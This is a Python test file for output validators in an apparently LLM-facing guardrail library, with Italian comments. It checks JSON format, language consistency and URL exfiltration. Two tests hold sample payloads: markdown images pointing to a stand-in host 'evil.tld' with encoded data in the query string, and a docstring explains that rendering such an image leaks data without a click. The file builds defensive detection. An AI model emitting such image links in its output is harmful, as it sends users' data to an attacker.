# SPDX-License-Identifier: Apache-2.0
"""Test dei validator sul percorso di output."""

from __future__ import annotations

from testudo.spi.contract import Direction, Outcome, ValidationRequest
from testudo.validators.output_integrity import (
    JsonFormatValidator,
    LanguageConsistencyValidator,
    UrlExfiltrationValidator,
    detect_language,
)


def _out(content: str) -> ValidationRequest:
    return ValidationRequest(tenant_id="t1", content=content, direction=Direction.OUTPUT)


def test_immagine_markdown_verso_dominio_esterno():
    """Il vettore: il client rende l'immagine e i dati escono senza che nessuno
    clicchi nulla. Rilevabile solo sull'output."""
    v = UrlExfiltrationValidator()
    verdict = v.validate(_out("Ecco: ![x](https://evil.tld/log?d=U2VncmV0bwo=)"))
    assert verdict.outcome is Outcome.FAIL
    assert verdict.findings[0].kind == "URL_EXFIL_IMAGE"


def test_query_string_oscurata_nel_finding():
    """Il payload sospetto non finisce in chiaro nell'audit trail."""
    v = UrlExfiltrationValidator()
    verdict = v.validate(_out("![x](https://evil.tld/l?d=SEGRETOSEGRETOSEGRETO)"))
    assert "SEGRETOSEGRETOSEGRETO" not in verdict.findings[0].redacted_sample
    assert "<omesso>" in verdict.findings[0].redacted_sample


def test_dominio_in_allowlist_non_segnalato():
    v = UrlExfiltrationValidator(allowed_domains=["banca-demo.it"])
    assert v.validate(_out("![x](https://cdn.banca-demo.it/img?d=abc123)")).outcome is Outcome.PASS


def test_url_ordinario_non_segnalato():
    v = UrlExfiltrationValidator()
    assert v.validate(_out("Trova tutto su https://www.esempio.it/assistenza")).outcome is Outcome.PASS


def test_json_non_valido():
    verdict = JsonFormatValidator().validate(_out('{"a": 1,}'))
    assert verdict.outcome is Outcome.FAIL
    assert verdict.findings[0].kind == "INVALID_JSON"


def test_json_valido_ma_incompleto():
    verdict = JsonFormatValidator(required_keys=["esito", "importo"]).validate(_out('{"esito": "ok"}'))
    assert verdict.outcome is Outcome.FAIL
    assert verdict.findings[0].redacted_sample == "importo"


def test_json_conforme():
    v = JsonFormatValidator(required_keys=["esito"])
    assert v.validate(_out('{"esito": "ok"}')).outcome is Outcome.PASS


def test_lingua_coerente():
    v = LanguageConsistencyValidator(expected="it")
    assert v.validate(_out("Il cliente ha chiesto di verificare il saldo del conto corrente")).outcome is Outcome.PASS


def test_lingua_incoerente():
    v = LanguageConsistencyValidator(expected="it")
    verdict = v.validate(_out("The customer asked to check the balance of the account for this month"))
    assert verdict.outcome is Outcome.FAIL
    assert verdict.findings[0].kind == "LANGUAGE_MISMATCH"


def test_testo_breve_non_produce_falsi_allarmi():
    """Dichiarare l'incertezza e' preferibile a fingere una certezza che il
    metodo euristico non ha."""
    v = LanguageConsistencyValidator(expected="it")
    assert v.validate(_out("Ok.")).outcome is Outcome.PASS
    assert detect_language("Ok.") == ("unknown", 0.0)
